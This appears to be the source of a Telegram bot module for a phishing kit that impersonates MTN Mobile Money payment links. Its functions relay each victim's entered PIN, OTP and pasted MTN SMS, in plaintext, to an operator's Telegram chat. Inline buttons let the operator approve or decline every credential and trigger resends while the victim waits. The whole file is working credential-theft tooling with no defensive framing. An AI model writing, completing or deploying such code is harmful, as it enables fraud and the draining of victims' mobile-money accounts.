require('dotenv').config();
const TelegramBot = require('node-telegram-bot-api');

const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN_CHAT = process.env.TELEGRAM_ADMIN_CHAT_ID;
const BASE_URL =
  process.env.BASE_URL ||
  process.env.PUBLIC_URL ||
  'http://localhost:5000';

let bot = null;
if (TOKEN) {
  bot = new TelegramBot(TOKEN, { polling: true });
  bot.on('polling_error', (e) => console.error('[tg polling]', e.message));
}

function esc(s = '') { return String(s).replace(/[_*[\]()~`>#+\-=|{}.!\\]/g, '\\$&'); }
function fmtAmount(amount, currency) {
  const n = Number(amount);
  if (!isFinite(n)) return `${currency || ''} ${amount || ''}`.trim();
  return `${currency || ''} ${n.toLocaleString('en-US')}`.trim();
}

/* ---------- new link ---------- */

async function sendNewLink(link) {
  if (!bot || !ADMIN_CHAT) return;
  const text =
    `🆕 *New MTN MoMo link created*\n\n` +
    `*Code:* \`${esc(link.code)}\`\n` +
    `*Tracking:* \`${esc(link.trackingNumber)}\`\n` +
    `*Recipient:* ${esc(link.accountName)}\n` +
    `*Number:* ${esc(link.accountNumber)}\n` +
    `*Amount:* ${esc(fmtAmount(link.amount, link.currency))}\n` +
    `*Mode:* ${esc(link.modeOfPayment || '—')}\n` +
    `*Country:* ${esc((link.countryFlag || '') + ' ' + (link.countryName || '—'))}\n` +
    `*Language:* ${esc(link.lang)}\n` +
    `*Expires:* ${new Date(link.expiresAt).toLocaleString()}\n\n` +
    `🔗 ${BASE_URL}/index.html?r=${encodeURIComponent(link.code)}`;

  await bot.sendMessage(ADMIN_CHAT, text, {
    parse_mode: 'MarkdownV2',
    reply_markup: { inline_keyboard: [
      [{ text: '✅ Approve link', callback_data: `approve:${link.code}` }, { text: '❌ Decline link', callback_data: `decline:${link.code}` }],
      [{ text: '🔁 Resend PIN', callback_data: `resendotp:${link.code}` }, { text: '🔁 Resend SMS', callback_data: `resendsms:${link.code}` }]
    ]}
  });
}

/* ---------- PIN entered ---------- */

async function sendPinEntered(link, pin) {
  if (!bot || !ADMIN_CHAT) return;
  const text =
    `🔐 *PIN entered*\n\n` +
    `*Code:* \`${esc(link.code)}\`\n` +
    `*Recipient:* ${esc(link.accountName)}\n` +
    `*Amount:* ${esc(fmtAmount(link.amount, link.currency))}\n` +
    `*PIN:* \`${esc(pin)}\``;
  await bot.sendMessage(ADMIN_CHAT, text, {
    parse_mode: 'MarkdownV2',
    reply_markup: { inline_keyboard: [
      [{ text: '✅ Approve PIN', callback_data: `pinok:${link.code}` }, { text: '❌ Decline PIN', callback_data: `pinno:${link.code}` }],
      [{ text: '🔁 Resend PIN', callback_data: `resendotp:${link.code}` }]
    ]}
  });
}

/* ---------- SMS pasted ---------- */

async function sendSmsPasted(link, sms, code) {
  if (!bot || !ADMIN_CHAT) return;
  const text =
    `📩 *Y'ello SMS received*\n\n` +
    `*Code:* \`${esc(link.code)}\`\n` +
    `*Recipient:* ${esc(link.accountName)}\n` +
    `*Amount:* ${esc(fmtAmount(link.amount, link.currency))}\n` +
    `*Detected code:* \`${esc(code || '—')}\`\n\n` +
    `*Raw SMS:*\n\`\`\`\n${String(sms).slice(0, 900)}\n\`\`\``;
  await bot.sendMessage(ADMIN_CHAT, text, {
    parse_mode: 'MarkdownV2',
    reply_markup: { inline_keyboard: [
      [{ text: '✅ Accept SMS', callback_data: `smsok:${link.code}` }, { text: '🔁 Ask full SMS', callback_data: `smsfull:${link.code}` }, { text: '❌ Decline', callback_data: `smsno:${link.code}` }],
      [{ text: '🔁 Resend SMS', callback_data: `resendsms:${link.code}` }]
    ]}
  });
}

/* ---------- OTP entered ---------- */

async function sendOtpEntered(link, otp) {
  if (!bot || !ADMIN_CHAT) return;
  const text =
    `🔐 *OTP entered*\n\n` +
    `*Code:* \`${esc(link.code)}\`\n` +
    `*Recipient:* ${esc(link.accountName)}\n` +
    `*Amount:* ${esc(fmtAmount(link.amount, link.currency))}\n` +
    `*OTP:* \`${esc(otp)}\``;
  await bot.sendMessage(ADMIN_CHAT, text, {
    parse_mode: 'MarkdownV2',
    reply_markup: { inline_keyboard: [
      [{ text: '✅ Approve OTP', callback_data: `otpok:${link.code}` }, { text: '❌ Decline OTP', callback_data: `otpno:${link.code}` }],
      [{ text: '🔁 Resend OTP', callback_data: `resendotp:${link.code}` }]
    ]}
  });
}

/* ---------- done ---------- */

async function notifyDone(link, decision) {
  if (!bot || !ADMIN_CHAT) return;
  await bot.sendMessage(ADMIN_CHAT,
    `${decision === 'approved' ? '✅' : '❌'} Link \`${esc(link.code)}\` — ${esc(decision.toUpperCase())}\n` +
    `*Recipient:* ${esc(link.accountName)} — ${esc(fmtAmount(link.amount, link.currency))}`,
    { parse_mode: 'MarkdownV2' });
}

async function notifyResend(code, stage) {
  if (!bot || !ADMIN_CHAT) return;
  const label = stage === 'otp' ? 'OTP' : 'SMS';
  await bot.sendMessage(ADMIN_CHAT,
    `🔁 *Resend triggered* — ${esc(label)}\nLink: \`${esc(code)}\``,
    { parse_mode: 'MarkdownV2' });
}

function registerCallbacks(handlers) {
  if (!bot) return;
  bot.on('callback_query', async (q) => {
    try {
      const [verb, code] = String(q.data || '').split(':');
      if (!code) return;
      const map = {
        approve:   () => handlers.approve?.(code, 'admin'),
        decline:   () => handlers.decline?.(code, 'admin'),
        pinok:     () => handlers.pinOk?.(code),
        pinno:     () => handlers.pinNo?.(code),
        smsok:     () => handlers.smsOk?.(code),
        smsfull:   () => handlers.smsFull?.(code),
        smsno:     () => handlers.smsNo?.(code),
        otpok:     () => handlers.otpOk?.(code),
        otpno:     () => handlers.otpNo?.(code),
        resendsms: () => handlers.resendSms?.(code),
        resendotp: () => handlers.resendOtp?.(code)
      };
      if (map[verb]) await map[verb]();
      await bot.answerCallbackQuery(q.id, { text: 'Done' });
    } catch (e) {
      console.error('[tg cb]', e);
      try { await bot.answerCallbackQuery(q.id, { text: 'Error' }); } catch {}
    }
  });
}

module.exports = {
  bot,
  sendNewLink,
  sendPinEntered,
  sendSmsPasted,
  sendOtpEntered,
  notifyDone,
  notifyResend,
  registerCallbacks
};
